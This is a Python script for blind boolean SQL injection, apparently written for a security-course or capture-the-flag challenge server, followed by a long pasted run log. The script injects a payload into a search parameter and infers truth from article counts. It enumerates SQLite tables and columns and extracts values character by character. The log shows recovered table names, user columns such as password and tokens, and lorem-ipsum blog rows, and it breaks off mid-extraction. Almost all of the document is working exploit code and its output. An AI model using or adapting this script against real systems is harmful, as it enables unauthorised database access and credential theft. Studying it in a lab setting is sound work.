import requests
import string
import re

SERVER = 'http://ssof2526.challenges.cwte.me:25262'
TIMEOUT = 60

def test_condition(condition):
    """Test if a SQL condition is TRUE or FALSE"""
    payload = f"' AND ({condition}) --"
    
    try:
        r = requests.get(SERVER, params={'search': payload}, timeout=TIMEOUT)
        
        # Check if we found any articles
        match = re.search(r'Found (\d+) article', r.text)
        if match:
            count = int(match.group(1))
            # If we found articles, condition is TRUE
            return count > 0
        return False

    except Exception as e:
        print(f"    Error: {e}")
        return False

def extract_string(sql_query, max_length=50):
    """Extract a string character by character"""
    result = ""
    charset = string.ascii_letters + string.digits + '_-!@#$%^&*(){}[]<>:;,. '
    
    print(f"[*] Extracting from: {sql_query[:60]}...")
    
    for pos in range(1, max_length + 1):
        found = False
        
        for char in charset:
            char_escaped = char.replace("'", "''")
            condition = f"SUBSTR(({sql_query}), {pos}, 1) = '{char_escaped}'"
            
            if test_condition(condition):
                result += char
                print(f"    Pos {pos}: '{char}' -> {result}")
                found = True
                break
        
        if not found:
            # End of string
            break
    
    return result

print("="*70)
print("  Blind SQL Injection Exploit")
print("="*70)

# Step 1: Confirm table count
#"""
print("\n[1] Counting tables...")
if test_condition("(SELECT COUNT(*) FROM sqlite_master WHERE type='table') = 3"):
    print("[+] Confirmed: 3 tables in database\n")
    table_count = 3
else:
    print("[-] Unexpected table count")
    table_count = 3
#"""

# Step 2: Extract table names
#"""
print("[2] Extracting table names...")
tables = []
for i in range(table_count):
    print(f"\n  Table {i+1}:")
    sql = f"SELECT name FROM sqlite_master WHERE type='table' LIMIT 1 OFFSET {i}"
    table_name = extract_string(sql)
    tables.append(table_name)
    print(f"  [+] Table {i+1}: '{table_name}'")

print(f"\n[+] All tables: {tables}")
#"""

# Step 3: Focus on each table
print("\n[3] Examining tables for flag...")
#tables = ["super_s_sof_secrets",] # this is the table that we are interested in
for table in tables:
    if table in ['sqlite_sequence']:
        continue
        
    print(f"\n{'='*70}")
    print(f"  TABLE: {table}")
    print('='*70)
    
    # Count columns
    print(f"\n[*] Getting column count...")
    col_count = 0
    for c in range(1, 10):
        if test_condition(f"(SELECT COUNT(*) FROM pragma_table_info('{table}')) = {c}"):
            col_count = c
            print(f"[+] {col_count} columns")
            break
    
    # Get column names
    print(f"\n[*] Extracting column names...")
    columns = []
    for j in range(col_count):
        sql = f"SELECT name FROM pragma_table_info('{table}') LIMIT 1 OFFSET {j}"
        col_name = extract_string(sql, 30)
        columns.append(col_name)
        print(f"  [+] Column {j+1}: '{col_name}'")
    
    # Count rows
    print(f"\n[*] Counting rows...")
    row_count = 0
    for r in range(0, 20):
        if test_condition(f"(SELECT COUNT(*) FROM {table}) = {r}"):
            row_count = r
            print(f"[+] {row_count} rows")
            break
    
    if row_count == 0:
        print("[*] Table is empty, skipping...")
        continue
    
    # Extract data
    print(f"\n[*] Extracting data from rows...")
    for row_idx in range(min(row_count, 5)):
        print(f"\n  --- Row {row_idx + 1} ---")
        for col in columns:
            sql = f"SELECT {col} FROM {table} LIMIT 1 OFFSET {row_idx}"
            value = extract_string(sql, 200)
            print(f"    {col}: {value}")

print("\n" + "="*70)
print("  Extraction Complete!")
print("="*70)

"""
======================================================================
  Blind SQL Injection Exploit
======================================================================

[1] Counting tables...
[+] Confirmed: 3 tables in database


[2] Extracting table names...

  Table 1:
[*] Extracting from: SELECT name FROM sqlite_master WHERE type='table' LIMIT 1 OF...
    Pos 1: 'u' -> u
    Pos 2: 's' -> us
    Pos 3: 'e' -> use
    Pos 4: 'r' -> user
  [+] Table 1: 'user'

  Table 2:
[*] Extracting from: SELECT name FROM sqlite_master WHERE type='table' LIMIT 1 OF...
    Pos 1: 'b' -> b
    Pos 2: 'l' -> bl
    Pos 3: 'o' -> blo
    Pos 4: 'g' -> blog
    Pos 5: '_' -> blog_
    Pos 6: 'p' -> blog_p
    Pos 7: 'o' -> blog_po
    Pos 8: 's' -> blog_pos
    Pos 9: 't' -> blog_post
  [+] Table 2: 'blog_post'

  Table 3:
[*] Extracting from: SELECT name FROM sqlite_master WHERE type='table' LIMIT 1 OF...
    Pos 1: 's' -> s
    Pos 2: 'u' -> su
    Pos 3: 'p' -> sup
    Pos 4: 'e' -> supe
    Pos 5: 'r' -> super
    Pos 6: '_' -> super_
    Pos 7: 's' -> super_s
    Pos 8: '_' -> super_s_
    Pos 9: 's' -> super_s_s
    Pos 10: 'o' -> super_s_so
    Pos 11: 'f' -> super_s_sof
    Pos 12: '_' -> super_s_sof_
    Pos 13: 's' -> super_s_sof_s
    Pos 14: 'e' -> super_s_sof_se
    Pos 15: 'c' -> super_s_sof_sec
    Pos 16: 'r' -> super_s_sof_secr
    Pos 17: 'e' -> super_s_sof_secre
    Pos 18: 't' -> super_s_sof_secret
    Pos 19: 's' -> super_s_sof_secrets
  [+] Table 3: 'super_s_sof_secrets'

[+] All tables: ['user', 'blog_post', 'super_s_sof_secrets']

[3] Examining tables for flag...

======================================================================
  TABLE: user
======================================================================

[*] Getting column count...
[+] 7 columns

[*] Extracting column names...
[*] Extracting from: SELECT name FROM pragma_table_info('user') LIMIT 1 OFFSET 0...
    Pos 1: 'i' -> i
    Pos 2: 'd' -> id
  [+] Column 1: 'id'
[*] Extracting from: SELECT name FROM pragma_table_info('user') LIMIT 1 OFFSET 1...
    Pos 1: 'u' -> u
    Pos 2: 's' -> us
    Pos 3: 'e' -> use
    Pos 4: 'r' -> user
    Pos 5: 'n' -> usern
    Pos 6: 'a' -> userna
    Pos 7: 'm' -> usernam
    Pos 8: 'e' -> username
  [+] Column 2: 'username'
[*] Extracting from: SELECT name FROM pragma_table_info('user') LIMIT 1 OFFSET 2...
    Pos 1: 'p' -> p
    Pos 2: 'a' -> pa
    Pos 3: 's' -> pas
    Pos 4: 's' -> pass
    Pos 5: 'w' -> passw
    Pos 6: 'o' -> passwo
    Pos 7: 'r' -> passwor
    Pos 8: 'd' -> password
  [+] Column 3: 'password'
[*] Extracting from: SELECT name FROM pragma_table_info('user') LIMIT 1 OFFSET 3...
    Pos 1: 'b' -> b
    Pos 2: 'i' -> bi
    Pos 3: 'o' -> bio
    Error: ('Connection aborted.', ConnectionResetError(104, 'Connection reset by peer'))
  [+] Column 4: 'bio'
[*] Extracting from: SELECT name FROM pragma_table_info('user') LIMIT 1 OFFSET 4...
    Pos 1: 'a' -> a
    Pos 2: 'g' -> ag
    Pos 3: 'e' -> age
  [+] Column 5: 'age'
[*] Extracting from: SELECT name FROM pragma_table_info('user') LIMIT 1 OFFSET 5...
    Pos 1: 't' -> t
    Pos 2: 'o' -> to
    Pos 3: 'k' -> tok
    Pos 4: 'e' -> toke
    Pos 5: 'n' -> token
    Pos 6: 's' -> tokens
  [+] Column 6: 'tokens'
[*] Extracting from: SELECT name FROM pragma_table_info('user') LIMIT 1 OFFSET 6...
    Pos 1: 'j' -> j
    Pos 2: 'a' -> ja
    Pos 3: 'c' -> jac
    Pos 4: 'k' -> jack
    Pos 5: 'p' -> jackp
    Pos 6: 'o' -> jackpo
    Pos 7: 't' -> jackpot
    Pos 8: '_' -> jackpot_
    Pos 9: 'v' -> jackpot_v
    Pos 10: 'a' -> jackpot_va
    Pos 11: 'l' -> jackpot_val
  [+] Column 7: 'jackpot_val'

[*] Counting rows...
[*] Table is empty, skipping...

======================================================================
  TABLE: blog_post
======================================================================

[*] Getting column count...
[+] 3 columns

[*] Extracting column names...
[*] Extracting from: SELECT name FROM pragma_table_info('blog_post') LIMIT 1 OFFS...
    Pos 1: 'i' -> i
    Pos 2: 'd' -> id
  [+] Column 1: 'id'
[*] Extracting from: SELECT name FROM pragma_table_info('blog_post') LIMIT 1 OFFS...
    Pos 1: 't' -> t
    Pos 2: 'i' -> ti
    Pos 3: 't' -> tit
    Pos 4: 'l' -> titl
    Pos 5: 'e' -> title
  [+] Column 2: 'title'
[*] Extracting from: SELECT name FROM pragma_table_info('blog_post') LIMIT 1 OFFS...
    Pos 1: 'c' -> c
    Pos 2: 'o' -> co
    Pos 3: 'n' -> con
    Pos 4: 't' -> cont
    Pos 5: 'e' -> conte
    Pos 6: 'n' -> conten
    Pos 7: 't' -> content
  [+] Column 3: 'content'

[*] Counting rows...
[+] 4 rows

[*] Extracting data from rows...

  --- Row 1 ---
[*] Extracting from: SELECT id FROM blog_post LIMIT 1 OFFSET 0...
    Pos 1: '3' -> 3
    id: 3
[*] Extracting from: SELECT title FROM blog_post LIMIT 1 OFFSET 0...
    Pos 1: 'F' -> F
    Pos 2: 'i' -> Fi
    Pos 3: 'n' -> Fin
    Pos 4: 'i' -> Fini
    Pos 5: 'b' -> Finib
    Pos 6: 'u' -> Finibu
    Pos 7: 's' -> Finibus
    Pos 8: ' ' -> Finibus 
    Pos 9: 'B' -> Finibus B
    Pos 10: 'o' -> Finibus Bo
    Pos 11: 'n' -> Finibus Bon
    Pos 12: 'o' -> Finibus Bono
    Pos 13: 'r' -> Finibus Bonor
    Pos 14: 'u' -> Finibus Bonoru
    Pos 15: 'm' -> Finibus Bonorum
    Pos 16: ' ' -> Finibus Bonorum 
    Pos 17: 'e' -> Finibus Bonorum e
    Pos 18: 't' -> Finibus Bonorum et
    Pos 19: ' ' -> Finibus Bonorum et 
    Pos 20: 'M' -> Finibus Bonorum et M
    Pos 21: 'a' -> Finibus Bonorum et Ma
    Pos 22: 'l' -> Finibus Bonorum et Mal
    Pos 23: 'o' -> Finibus Bonorum et Malo
    Pos 24: 'r' -> Finibus Bonorum et Malor
    Pos 25: 'u' -> Finibus Bonorum et Maloru
    Pos 26: 'm' -> Finibus Bonorum et Malorum
    title: Finibus Bonorum et Malorum
[*] Extracting from: SELECT content FROM blog_post LIMIT 1 OFFSET 0...
    Pos 1: 'I' -> I
    Pos 2: 'd' -> Id
    Pos 3: ' ' -> Id 
    Pos 4: 'l' -> Id l
    Pos 5: 'e' -> Id le
    Pos 6: 'o' -> Id leo
    Pos 7: ' ' -> Id leo 
    Pos 8: 'i' -> Id leo i
    Pos 9: 'n' -> Id leo in
    Pos 10: ' ' -> Id leo in 
    Pos 11: 'v' -> Id leo in v
    Pos 12: 'i' -> Id leo in vi
    Pos 13: 't' -> Id leo in vit
    Pos 14: 'a' -> Id leo in vita
    Pos 15: 'e' -> Id leo in vitae
    Pos 16: ' ' -> Id leo in vitae 
    Pos 17: 't' -> Id leo in vitae t
    Pos 18: 'u' -> Id leo in vitae tu
    Pos 19: 'r' -> Id leo in vitae tur
    Pos 20: 'p' -> Id leo in vitae turp
    Pos 21: 'i' -> Id leo in vitae turpi
    Pos 22: 's' -> Id leo in vitae turpis
    Pos 23: ' ' -> Id leo in vitae turpis 
    Pos 24: 'm' -> Id leo in vitae turpis m
    Pos 25: 'a' -> Id leo in vitae turpis ma
    Pos 26: 's' -> Id leo in vitae turpis mas
    Pos 27: 's' -> Id leo in vitae turpis mass
    Pos 28: 'a' -> Id leo in vitae turpis massa
    Pos 29: ' ' -> Id leo in vitae turpis massa 
    Pos 30: 's' -> Id leo in vitae turpis massa s
    Pos 31: 'e' -> Id leo in vitae turpis massa se
    Pos 32: 'd' -> Id leo in vitae turpis massa sed
    Pos 33: ' ' -> Id leo in vitae turpis massa sed 
    Pos 34: 'e' -> Id leo in vitae turpis massa sed e
    Pos 35: 'l' -> Id leo in vitae turpis massa sed el
    Pos 36: 'e' -> Id leo in vitae turpis massa sed ele
    Pos 37: 'm' -> Id leo in vitae turpis massa sed elem
    Pos 38: 'e' -> Id leo in vitae turpis massa sed eleme
    Pos 39: 'n' -> Id leo in vitae turpis massa sed elemen
    Pos 40: 't' -> Id leo in vitae turpis massa sed element
    Pos 41: 'u' -> Id leo in vitae turpis massa sed elementu
    Pos 42: 'm' -> Id leo in vitae turpis massa sed elementum
    Pos 43: ' ' -> Id leo in vitae turpis massa sed elementum 
    Pos 44: 't' -> Id leo in vitae turpis massa sed elementum t
    Pos 45: 'e' -> Id leo in vitae turpis massa sed elementum te
    Pos 46: 'm' -> Id leo in vitae turpis massa sed elementum tem
    Pos 47: 'p' -> Id leo in vitae turpis massa sed elementum temp
    Pos 48: 'u' -> Id leo in vitae turpis massa sed elementum tempu
    Pos 49: 's' -> Id leo in vitae turpis massa sed elementum tempus
    Pos 50: ' ' -> Id leo in vitae turpis massa sed elementum tempus 
    Pos 51: 'e' -> Id leo in vitae turpis massa sed elementum tempus e
    Pos 52: 'g' -> Id leo in vitae turpis massa sed elementum tempus eg
    Pos 53: 'e' -> Id leo in vitae turpis massa sed elementum tempus ege
    Pos 54: 's' -> Id leo in vitae turpis massa sed elementum tempus eges
    Pos 55: 't' -> Id leo in vitae turpis massa sed elementum tempus egest
    Pos 56: 'a' -> Id leo in vitae turpis massa sed elementum tempus egesta
    Pos 57: 's' -> Id leo in vitae turpis massa sed elementum tempus egestas
    Pos 58: '.' -> Id leo in vitae turpis massa sed elementum tempus egestas.
    Pos 59: ' ' -> Id leo in vitae turpis massa sed elementum tempus egestas. 
    Pos 60: 'S' -> Id leo in vitae turpis massa sed elementum tempus egestas. S
    Pos 61: 'e' -> Id leo in vitae turpis massa sed elementum tempus egestas. Se
    Pos 62: 'd' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed
    Pos 63: ' ' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed 
    Pos 64: 't' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed t
    Pos 65: 'u' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed tu
    Pos 66: 'r' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed tur
    Pos 67: 'p' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turp
    Pos 68: 'i' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpi
    Pos 69: 's' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis
    Pos 70: ' ' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis 
    Pos 71: 't' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis t
    Pos 72: 'i' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis ti
    Pos 73: 'n' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tin
    Pos 74: 'c' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tinc
    Pos 75: 'i' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tinci
    Pos 76: 'd' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincid
    Pos 77: 'u' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidu
    Pos 78: 'n' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidun
    Pos 79: 't' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt
    Pos 80: ' ' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt 
    Pos 81: 'i' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt i
    Pos 82: 'd' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id
    Pos 83: ' ' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id 
    Pos 84: 'a' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id a
    Pos 85: 'l' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id al
    Pos 86: 'i' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id ali
    Pos 87: 'q' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliq
    Pos 88: 'u' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliqu
    Pos 89: 'e' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id alique
    Pos 90: 't' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet
    Pos 91: '.' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet.
    Pos 92: ' ' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. 
    Pos 93: 'A' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. A
    Pos 94: 'm' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Am
    Pos 95: 'e' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Ame
    Pos 96: 't' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet
    Pos 97: ' ' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet 
    Pos 98: 'm' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet m
    Pos 99: 'a' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet ma
    Pos 100: 's' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet mas
    Pos 101: 's' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet mass
    Pos 102: 'a' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa
    Pos 103: ' ' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa 
    Pos 104: 'v' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa v
    Pos 105: 'i' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vi
    Pos 106: 't' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vit
    Pos 107: 'a' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vita
    Pos 108: 'e' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae
    Pos 109: ' ' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae 
    Pos 110: 't' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae t
    Pos 111: 'o' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae to
    Pos 112: 'r' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tor
    Pos 113: 't' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tort
    Pos 114: 'o' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae torto
    Pos 115: 'r' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor
    Pos 116: ' ' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor 
    Pos 117: 'c' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor c
    Pos 118: 'o' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor co
    Pos 119: 'n' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor con
    Pos 120: 'd' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor cond
    Pos 121: 'i' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condi
    Pos 122: 'm' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condim
    Pos 123: 'e' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condime
    Pos 124: 'n' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimen
    Pos 125: 't' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condiment
    Pos 126: 'u' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentu
    Pos 127: 'm' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum
    Pos 128: '.' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum.
    Pos 129: ' ' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. 
    Pos 130: 'P' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. P
    Pos 131: 'h' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Ph
    Pos 132: 'a' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pha
    Pos 133: 'r' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Phar
    Pos 134: 'e' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Phare
    Pos 135: 't' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pharet
    Pos 136: 'r' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pharetr
    Pos 137: 'a' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pharetra
    Pos 138: ' ' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pharetra 
    Pos 139: 's' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pharetra s
    Pos 140: 'i' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pharetra si
    Pos 141: 't' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pharetra sit
    Pos 142: ' ' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pharetra sit 
    Pos 143: 'a' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pharetra sit a
    Pos 144: 'm' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pharetra sit am
    Pos 145: 'e' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pharetra sit ame
    Pos 146: 't' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pharetra sit amet
    Pos 147: ' ' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pharetra sit amet 
    Pos 148: 'a' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pharetra sit amet a
    Pos 149: 'l' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pharetra sit amet al
    Pos 150: 'i' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pharetra sit amet ali
    Pos 151: 'q' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pharetra sit amet aliq
    Pos 152: 'u' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pharetra sit amet aliqu
    Pos 153: 'a' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pharetra sit amet aliqua
    Pos 154: 'm' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pharetra sit amet aliquam
    Pos 155: ' ' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pharetra sit amet aliquam 
    Pos 156: 'i' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pharetra sit amet aliquam i
    Pos 157: 'd' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pharetra sit amet aliquam id
    Pos 158: ' ' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pharetra sit amet aliquam id 
    Pos 159: 'd' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pharetra sit amet aliquam id d
    Pos 160: 'i' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pharetra sit amet aliquam id di
    Pos 161: 'a' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pharetra sit amet aliquam id dia
    Pos 162: 'm' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pharetra sit amet aliquam id diam
    Pos 163: ' ' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pharetra sit amet aliquam id diam 
    Pos 164: 'm' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pharetra sit amet aliquam id diam m
    Pos 165: 'a' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pharetra sit amet aliquam id diam ma
    Pos 166: 'e' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pharetra sit amet aliquam id diam mae
    Pos 167: 'c' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pharetra sit amet aliquam id diam maec
    Pos 168: 'e' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pharetra sit amet aliquam id diam maece
    Pos 169: 'n' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pharetra sit amet aliquam id diam maecen
    Pos 170: 'a' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pharetra sit amet aliquam id diam maecena
    Pos 171: 's' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pharetra sit amet aliquam id diam maecenas
    Pos 172: ' ' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pharetra sit amet aliquam id diam maecenas 
    Pos 173: 'u' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pharetra sit amet aliquam id diam maecenas u
    Pos 174: 'l' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pharetra sit amet aliquam id diam maecenas ul
    Pos 175: 't' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pharetra sit amet aliquam id diam maecenas ult
    Pos 176: 'r' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pharetra sit amet aliquam id diam maecenas ultr
    Pos 177: 'i' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pharetra sit amet aliquam id diam maecenas ultri
    Pos 178: 'c' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pharetra sit amet aliquam id diam maecenas ultric
    Pos 179: 'i' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pharetra sit amet aliquam id diam maecenas ultrici
    Pos 180: 'e' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pharetra sit amet aliquam id diam maecenas ultricie
    Pos 181: 's' -> Id leo in vitae turpis massa sed elementum tempus egestas. Sed turpis tincidunt id aliquet. Amet massa vitae tortor condimentum. Pharetra sit amet aliquam id diam maecenas ultricies
